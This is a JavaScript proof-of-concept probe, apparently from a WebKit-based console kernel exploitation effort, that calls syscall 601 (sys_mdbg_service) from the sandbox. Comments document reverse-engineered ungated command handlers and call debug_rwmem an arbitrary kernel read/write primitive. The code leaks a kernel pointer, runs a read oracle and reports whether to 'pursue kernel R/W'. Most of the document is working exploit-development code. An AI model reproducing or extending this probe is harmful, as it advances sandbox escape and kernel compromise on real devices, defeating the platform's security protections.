// sys_mdbg_service (syscall 601) reachability + debug_rwmem probe.
//
// FINDING (14.22 IDA, 2026-12-05): sys_mdbg_service @0xffffffff80ecdbf0 has NO entry gate —
// it goes straight to switch(*(u32*)uap). Many command cases ARE cap-62 gated (case 0xA, 0x18),
// but others are NOT. In particular:
//   - case 0  : v297=*(td_proc+0x560); copyout(&v297, arg1, 8)  -> benign kernel-pointer READ.
//   - case 0x21: builds a uio {iov=arg-local 2B buf, off=arg2, resid=2} and calls debug_rwmem
//                (0x80c49c60) to READ 2 bytes at arg2 into a kernel buffer, then returns 0 if
//                those 2 bytes == {0xCD,0x41}, else 35; 14 if debug_rwmem failed. UNGATED.
// debug_rwmem is a physical-window memory R/W primitive (resolves target page via the proc pmap,
// maps a 0x4000 kernel window, uiomove). If syscall 601 is callable from the WebKit sandbox, this
// is a path to arbitrary kernel R/W (other ungated mdbg sub-handlers pass a USER-controlled uio).
//
// THIS PROBE IS NON-DESTRUCTIVE: it only (1) calls cmd 0 to leak a kernel pointer, and (2) calls
// cmd 0x21 to read 2 bytes of OUR OWN userland buffers (0xCD41 and 0x0000). No kernel writes, no
// risky targets. The whole point is reachability: does the sandbox even let us call syscall 601?
//
// Beacons: MDBG. Swap over payload.js, lint, reopen the User's Guide.

const MDBG_SYS = 601;

function mdbg_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let mdbg = null;

function poc_run() {
  const backing = native_context.stage.backing;

  // output buffer for cmd 0 (8-byte kernel pointer copyout target)
  const out8 = malloc(8);
  write64(out8, 0);

  // userland 2-byte buffers for the cmd-0x21 read oracle (reads OUR memory)
  const ubMagic = malloc(8);
  write64(ubMagic, 0);
  write8(ubMagic + 0, 0xcd); // so debug_rwmem reading here sees {0xCD,0x41} -> result 0
  write8(ubMagic + 1, 0x41);
  const ubZero = malloc(8);
  write64(ubZero, 0); // reads {0x00,0x00} -> result 35 (read happened, magic mismatch)

  // cmd 0: mdbg_service(0, out8, 0) -> copyout *(td_proc+0x560) into out8
  const c0 = mdbg_syscall(MDBG_SYS, [0, out8, 0]);
  // cmd 0x21: mdbg_service(0x21, 0, target) -> debug_rwmem reads 2 bytes at target
  const c21_magic = mdbg_syscall(MDBG_SYS, [0x21, 0, ubMagic]);
  const c21_zero = mdbg_syscall(MDBG_SYS, [0x21, 0, ubZero]);
  // cmd 0x21 on a deliberately-unmapped address -> expect error (14) if the call actually derefs
  const c21_bad = mdbg_syscall(MDBG_SYS, [0x21, 0, 0x0000414100000000]);

  mdbg = {
    c0_slot: 1,
    c21_magic_slot: 2,
    c21_zero_slot: 3,
    c21_bad_slot: 4,
    out8_off: out8 - backing,
  };
  return [c0, c21_magic, c21_zero, c21_bad];
}

function poc_main() {
  if (!mdbg) {
    beacon('MDBG', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u = (i) => slot(i) >>> 0;
  const c0 = slot(mdbg.c0_slot);
  const leakLo = stage_view.getUint32(mdbg.out8_off, true) >>> 0;
  const leakHi = stage_view.getUint32(mdbg.out8_off + 4, true) >>> 0;
  beacon(
    'MDBG',
    `sc601_cmd0_ret=0x${u(mdbg.c0_slot).toString(16)} (int=${c0}) ` +
      `leak=0x${leakHi.toString(16).padStart(8, '0')}${leakLo.toString(16).padStart(8, '0')}`,
  );
  flush_beacons();
  // 78=ENOSYS (no such syscall / masked), 1=EPERM, 13=EACCES => sandbox-blocked.
  // 0 with a 0xffffffff... leak => CALLABLE and a kernel read works.
  beacon(
    'MDBG',
    `cmd0x21: magic_ret=0x${u(mdbg.c21_magic_slot).toString(16)} ` +
      `zero_ret=0x${u(mdbg.c21_zero_slot).toString(16)} ` +
      `bad_ret=0x${u(mdbg.c21_bad_slot).toString(16)}`,
  );
  flush_beacons();
  // Interpretation (only meaningful if cmd0 was callable):
  //   magic_ret==0  AND zero_ret==35(0x23) AND bad_ret==14(0xe)
  //     => debug_rwmem resolves + reads arbitrary addresses in our proc context == kernel R/W path.
  beacon(
    'MDBG',
    `VERDICT: sc601 ${c0 === 78 || u(mdbg.c0_slot) === 1 || u(mdbg.c0_slot) === 13 ? 'BLOCKED by sandbox' : 'CALLABLE — debug_rwmem reachable, pursue kernel R/W'}`,
  );
  flush_beacons();
}
